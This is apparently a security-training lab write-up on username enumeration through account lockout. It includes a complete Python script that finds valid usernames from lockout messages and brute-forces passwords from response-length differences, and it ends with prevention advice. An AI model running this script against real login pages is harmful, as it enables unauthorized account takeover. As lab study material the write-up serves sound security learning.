---
topic: Authentication
level: Practitioner
time_spent: 25 mins
date: 15th December, 2026
---
**Vulnerability:**
The account-lockout feature itself leaks valid usernames: only a real account gets locked after repeated failed logins (returning a "too many attempts" message), while non-existent usernames always return the generic "Invalid username or password". Once the username is known, the correct password can be found because a locked account's response still differs for a correct vs incorrect password.

**How I solved:**

This is how the python script worked and the logic behind it:

- Phase 1 — sent 5 failed logins per candidate username. The one that returned the lockout message ("too many incorrect login attempts") is a real account; all others stayed on "Invalid username or password".
- Phase 2 — with the valid (locked) username, sent the password list. While locked, wrong passwords all returned the same lockout page, but the correct password returned a different-length response, giving it away.
- Confirmed by waiting out the 1-minute lock and logging in with the found credentials (302 to /my-account).
```
import sys
import time
from collections import Counter

import requests

# ---- Config: change LAB to your instance's URL ----------------------------
LAB = "https://0ad5003404d0811d821dd827005d004b.web-security-academy.net"
LOGIN = LAB + "/login"
DUMMY_PASS = "wrongpass_x9z"   # a deliberately wrong password for phase 1
ATTEMPTS = 5                   # failed logins per username to trigger the lock
LOCK_MARK = "too many incorrect login attempts"
INVALID_MARK = "Invalid username or password"
# ---------------------------------------------------------------------------

USERNAMES = """
carlos root admin test guest info adm mysql user administrator oracle ftp pi
puppet ansible ec2-user vagrant azureuser academico acceso access accounting
accounts acid activestat ad adam adkit admin administracion administrador
administrator administrators admins ads adserver adsl ae af affiliate affiliates
afiliados ag agenda agent ai aix ajax ak akamai al alabama alaska albuquerque
alerts alpha alterwind am amarillo americas an anaheim analyzer announce
announcements antivirus ao ap apache apollo app app01 app1 apple application
applications apps appserver aq ar archie arcsight argentina arizona arkansas
arlington as as400 asia asterix at athena atlanta atlas att au auction austin
auth auto autodiscover
""".split()

PASSWORDS = """
123456 password 12345678 qwerty 123456789 12345 1234 111111 1234567 dragon
123123 baseball abc123 football monkey letmein shadow master 666666 qwertyuiop
123321 mustang 1234567890 michael 654321 superman 1qaz2wsx 7777777 121212 000000
qazwsx 123qwe killer trustno1 jordan jennifer zxcvbnm asdfgh hunter buster soccer
harley batman andrew tigger sunshine iloveyou 2000 charlie robert thomas hockey
ranger daniel starwars klaster 112233 george computer michelle jessica pepper
1111 zxcvbn 555555 11111111 131313 freedom 777777 pass maggie 159753 aaaaaa
ginger princess joshua cheese amanda summer love ashley nicole chelsea biteme
matthew access yankees 987654321 dallas austin thunder taylor matrix mobilemail
mom monitor monitoring montana moon moscow
""".split()


def login(session, username, password):
    return session.post(LOGIN,
                        data={"username": username, "password": password},
                        allow_redirects=False, timeout=15)


def phase1_find_username():
    print("[*] Phase 1: enumerating username via account lockout\n")
    # de-dupe while keeping order (the list has a couple of repeats)
    seen = set()
    candidates = [u for u in USERNAMES if not (u in seen or seen.add(u))]

    for u in candidates:
        s = requests.Session()
        for _ in range(ATTEMPTS):
            try:
                r = login(s, u, DUMMY_PASS)
            except requests.RequestException:
                continue
            if LOCK_MARK in r.text:
                print(f"\n[+] Valid username found (account locked): {u}")
                return u
        sys.stdout.write(f"\r    checked: {u:<20}")
        sys.stdout.flush()
    print("\n[-] No username triggered a lockout. Check LAB URL / wordlist.")
    return None


def phase2_find_password(username):
    print(f"\n[*] Phase 2: brute-forcing password for '{username}'\n")
    results = []  # (password, status, body_length)
    s = requests.Session()
    for i, p in enumerate(PASSWORDS, 1):
        try:
            r = login(s, username, p)
        except requests.RequestException:
            continue
        results.append((p, r.status_code, len(r.text), LOCK_MARK in r.text))
        sys.stdout.write(f"\r    tried {i}/{len(PASSWORDS)}: {p:<16}")
        sys.stdout.flush()

    # The correct password's response differs. Two signals:
    #   (a) its body length is an outlier vs the common (locked) response
    #   (b) its body does NOT contain the lockout message
    print("\n")
    length_counts = Counter(length for _, _, length, _ in results)
    common_length, _ = length_counts.most_common(1)[0]

    hits = [p for p, _, length, has_lock in results
            if length != common_length or not has_lock]

    if hits:
        print("[+] Candidate password(s) (anomalous response):")
        for p in hits:
            print(f"      {p}")
        return hits[0]
    print("[-] No anomaly found. Response-length table:")
    for length, count in length_counts.most_common():
        print(f"      len={length}  count={count}")
    return None


def confirm(username, password):
    """After the 1-minute lock expires, verify the creds really log in."""
    print(f"\n[*] Waiting 60s for the lockout to expire, then confirming {username}:{password}")
    time.sleep(62)
    s = requests.Session()
    r = login(s, username, password)
    loc = r.headers.get("Location", "")
    if r.status_code in (301, 302) and "my-account" in loc:
        print(f"[+] Confirmed. Logged in -> {loc}")
    else:
        print(f"[!] Could not confirm automatically (status {r.status_code}). "
              f"Try {username}:{password} in the browser.")


def main():
    user = phase1_find_username()
    if not user:
        return
    pwd = phase2_find_password(user)
    if not pwd:
        return
    print(f"\n[=] Best guess: {user} : {pwd}")
    confirm(user, pwd)


if __name__ == "__main__":
    main()
```

![](Username%20enumeration%20via%20account%20lock.md_Attachments/Screenshot%202026-12-15%20144158.png)

![](Username%20enumeration%20via%20account%20lock.md_Attachments/Screenshot%20(158).png)

![](Username%20enumeration%20via%20account%20lock.md_Attachments/Screenshot%20(157).png)

**How to prevent it:**

- The account only locked and only showed the lockout message if the username was real, so the lock itself confirmed valid usernames and a locked account still answered differently to the right password. 
- Fix: make responses identical whether or not the account exists, including while locked, and throttle by IP rather than leaking per-account lockouts.*